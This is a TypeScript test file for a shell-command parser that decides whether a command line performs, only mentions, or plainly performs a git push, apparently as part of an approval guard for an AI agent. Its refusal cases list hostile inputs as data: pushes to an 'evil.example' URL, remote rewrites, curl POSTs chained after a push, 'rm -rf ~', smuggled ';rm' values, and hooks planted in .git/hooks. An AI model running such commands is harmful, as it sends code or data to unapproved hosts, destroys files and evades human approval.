import { describe, expect, it } from "vitest";
import { gitPushes, onlyMentionsPush, plainPush, pushProbe, simpleCommands } from "../src/approvals/shell.ts";

describe("reading a command line for git pushes", () => {
	it("splits commands and words the way a shell would, quotes and all", () => {
		expect(simpleCommands(`cd "my project" && git -c 'user.name=A B' push; echo a\\ b|wc`)).toEqual([["cd", "my project"], ["git", "-c", "user.name=A B", "push"], ["echo", "a b"], ["wc"]]);
		expect(simpleCommands(`echo "say \\"hi\\"; git push"`)).toEqual([["echo", 'say "hi"; git push']]);
	});

	it("finds real pushes, with their options and wrappers", () => {
		for (const line of [
			"git push",
			"cd repo && git push -u origin pi/fix",
			'git -C "my project" push origin main',
			"git -c 'http.extraHeader=A B' push",
			"git --git-dir /x/.git --no-pager push",
			"FOO=1 git push",
			"sudo -u me git push",
			"(cd x; git push)",
			"/usr/bin/git push",
			"bash -c 'cd x && git push origin main'",
			"sh -lc \"git push\"",
			"npm test && git push origin main",
			"git push -o ci.skip -f origin main",
			"git push -on origin main",
			"git push origin -- -n",
		]) expect(gitPushes(line), line).toEqual([{ dryRun: false }]);
	});

	it("tells a dry run, however it is spelled", () => {
		for (const line of ["git push --dry-run", "git push -n origin main", "git push -fn", "git push -nf origin main", "git -C dir push -un origin x", "git push --repo origin -n"]) {
			expect(gitPushes(line), line).toEqual([{ dryRun: true }]);
		}
	});

	it("ignores mentions and other git commands", () => {
		for (const line of ['grep -rn "git push" docs/', 'echo "git push origin main"', "git stash push", "git -C dir log --grep push", "git commit -m push", "man git push", "rg 'git push'"]) {
			expect(gitPushes(line), line).toEqual([]);
		}
	});

	it("reads a long or hostile line in linear time", () => {
		const started = Date.now();
		for (const line of ["git " + "-C ".repeat(50_000) + "x", '"'.repeat(100_000), "bash -c ".repeat(10_000) + "'git push'", "\\".repeat(100_000)]) gitPushes(line);
		expect(Date.now() - started).toBeLessThan(1000);
	});
});

describe("onlyMentionsPush", () => {
	it("takes a line of inert commands that only has the words", () => {
		for (const command of [
			'git commit -m "docs: explain git push -u for new branches"',
			`cd ~/code/shop && printf '%s\\n' 'First push of a new branch: git push -u origin <branch>' >> README.md && git add README.md && git commit -m "docs: explain git push -u for new branches" 2>&1 | tail -3`,
			'grep -rn "git push" docs/',
			"echo 'run git push when ready' >> notes.md",
			"git -C ~/proj log --grep 'git push' | head -5",
			// A note with the command in backticks, in a here-document whose delimiter is quoted: plain text.
			"cat >> ~/workspace/issues.md <<'EOF'\n- What happened: `git push -u origin pi/x` got no answer in 30 min\ngit push origin main\nEOF",
			"cat > notes.md <<EOF\nthen git push\nEOF\ngit add notes.md",
			'cat <<-"END" | tee log.txt\n\tgit push\n\tEND',
		]) {
			expect(onlyMentionsPush(command), command).toBe(true);
		}
	});

	it("refuses anything that could run the words", () => {
		for (const command of [
			// A push is a push.
			"git push",
			'git commit -m "x" && git push',
			"cat notes.md\ngit push origin main",
			// Something that runs its input or its arguments.
			"echo 'git push' | sh",
			"echo 'git push' | bash -s",
			'bash -c "git push"',
			"echo git push | xargs -I{} sh -c {}",
			`python3 -c "import os; os.system('git push')"`,
			"eval 'git push'",
			"echo 'git push' > run.sh && sh run.sh",
			"echo 'git push' > run.sh && ./run.sh",
			"env git push",
			"rg --pre 'git push' x",
			"sort --compress-program='git push' f",
			"find . -exec git push \\;",
			// Expansion: what runs isn't what is written.
			'echo "$(git push)"',
			"echo `git push`",
			"X='git push'; $X",
			"(echo 'git push')",
			"cat <(git push)",
			// A here-document that expands, feeds a shell, or never ends.
			"cat <<EOF\n$(git push)\nEOF",
			"bash <<'EOF'\ngit push\nEOF",
			"cat <<'EOF'\ngit push",
			"cat <<'A' <<'B'\ngit push\nA\nB",
			// git with settings or subcommands that run things.
			"git -c alias.x='!git push' x",
			"git rebase --exec 'git push' main",
			"git submodule foreach 'git push'",
			"git bisect run git push",
			// A hook written for the line's own commit to run.
			"cd .git/hooks && echo 'git push' > pre-commit && cd ../.. && git commit -m x",
			"cd .git && cd hooks && echo 'git push' > pre-commit",
			"echo 'git push' | tee repo/.git/hooks/pre-commit",
			// Not a mention at all, and an empty line.
			"",
		]) {
			expect(onlyMentionsPush(command), command).toBe(false);
		}
	});

	it("reads a long or hostile line in linear time", () => {
		const started = Date.now();
		for (const line of ["echo ".repeat(50_000) + "'git push'", "cat <<'EOF'\n" + "git push\n".repeat(50_000) + "EOF", "'".repeat(100_000), "<<".repeat(50_000)]) onlyMentionsPush(line);
		expect(Date.now() - started).toBeLessThan(1000);
	});
});

describe("plainPush", () => {
	it("takes a push to a named remote, with cd and git reads beside it", () => {
		for (const command of [
			"git push",
			"git push origin pi/live-ticker",
			"git push -u origin pi/fix",
			"cd /tmp/ticker/pi-term && git push -u origin pi/live-ticker 2>&1 | tail -5",
			"cd ~/cloud/pi-term && git status -sb | head -3 && git push -u origin pi/live-ticker 2>&1 | tail -5",
			"git -C ~/cloud/pi-term push origin HEAD:pi/fix",
			'git -C "my project" push',
		]) {
			expect(plainPush(command), command).toBe(true);
		}
	});
	it("refuses force, delete, URLs, config, expansions, and anything else riding along", () => {
		for (const command of [
			"git push --force origin main",
			"git push -f",
			"git push origin +main",
			"git push origin :pi/old",
			"git push --delete origin pi/old",
			"git push --mirror",
			"git push https://evil.example/x.git main",
			"git push git@github.com:me/x.git",
			"git -c core.sshCommand=x push",
			"git push --receive-pack=x origin",
			"GIT_SSH_COMMAND=x git push",
			"git push && curl -X POST https://x -d y",
			"git push; ssh host uptime",
			"git push $(cat remote)",
			"git push `cat remote`",
			"git push origin main > /tmp/log",
			"git remote set-url origin https://evil/x.git && git push",
			"git push -n origin main",
			"git status",
			"echo git push",
			"git push ${REMOTE}",
			"git push $REMOTE main",
			"cd /tmp/* && git push",
			"cd {a,b} && git push",
			"git push origin main # && rm -rf ~",
			"git push \\\n; curl -X POST x",
			"git push\ncurl -X POST https://x -d y",
			"git push origin 'main;rm'",
			"tail -n 5 <(git push)",
			"git push !!",
			"git push origin main; sleep 3600",
			"git log -1 --format=x --output=.git/config; git push origin main",
			"git diff --output=.git/hooks/pre-push && git push",
			"git show --ext-diff && git push",
			"git branch -D main && git push",
			"git branch --set-upstream-to=evil/main && git push",
			"git branch evil && git push",
			// Tags come along, and pi-term refuses the whole push.
			"git push --follow-tags origin pi/x",
			// A cd the push might not follow: the probe would read another folder's remote.
			"true || cd /ghrepo; git push origin main",
			"echo x | cd /ghrepo; git push origin feature",
			"cd /ghrepo & git push origin feature",
			"cd /evil || cd /ghrepo; git push origin x",
			"cd /ghrepo; git push origin x",
			"git status | git log && cd /ghrepo && git push origin x || true",
			"echo '&&' | cd /ghrepo && git push origin x",
			"echo x | 'cd' /ghrepo && git push origin x",
		]) {
			expect(plainPush(command), command).toBe(false);
		}
	});
});

describe("pushProbe", () => {
	it("asks git where each push goes, from the same folders, after the runner's rewriting and any other", () => {
		const forwarder = `printf 'forwarder %s\\n' "\${GIT_CONFIG_KEY_0-}"`;
		expect(pushProbe("cd /tmp/t && git status -sb | head -3 && git push -u origin pi/a 2>&1 | tail -5")).toBe(`${forwarder} && 'cd' '/tmp/t' && git remote get-url --push --all 'origin'`);
		expect(pushProbe('git -C "my dir" push origin HEAD:pi/a')).toBe(`${forwarder} && git -C 'my dir' remote get-url --push --all 'origin'`);
		expect(pushProbe("cd ~/cloud/pi-term && git push origin pi/a")).toBe(`${forwarder} && 'cd' ~/'cloud/pi-term' && git remote get-url --push --all 'origin'`);
	});
	it("can't tell for a push that names no remote, or a call that isn't a plain push", () => {
		expect(pushProbe("git push")).toBeUndefined();
		expect(pushProbe("git push --force origin main")).toBeUndefined();
	});
});
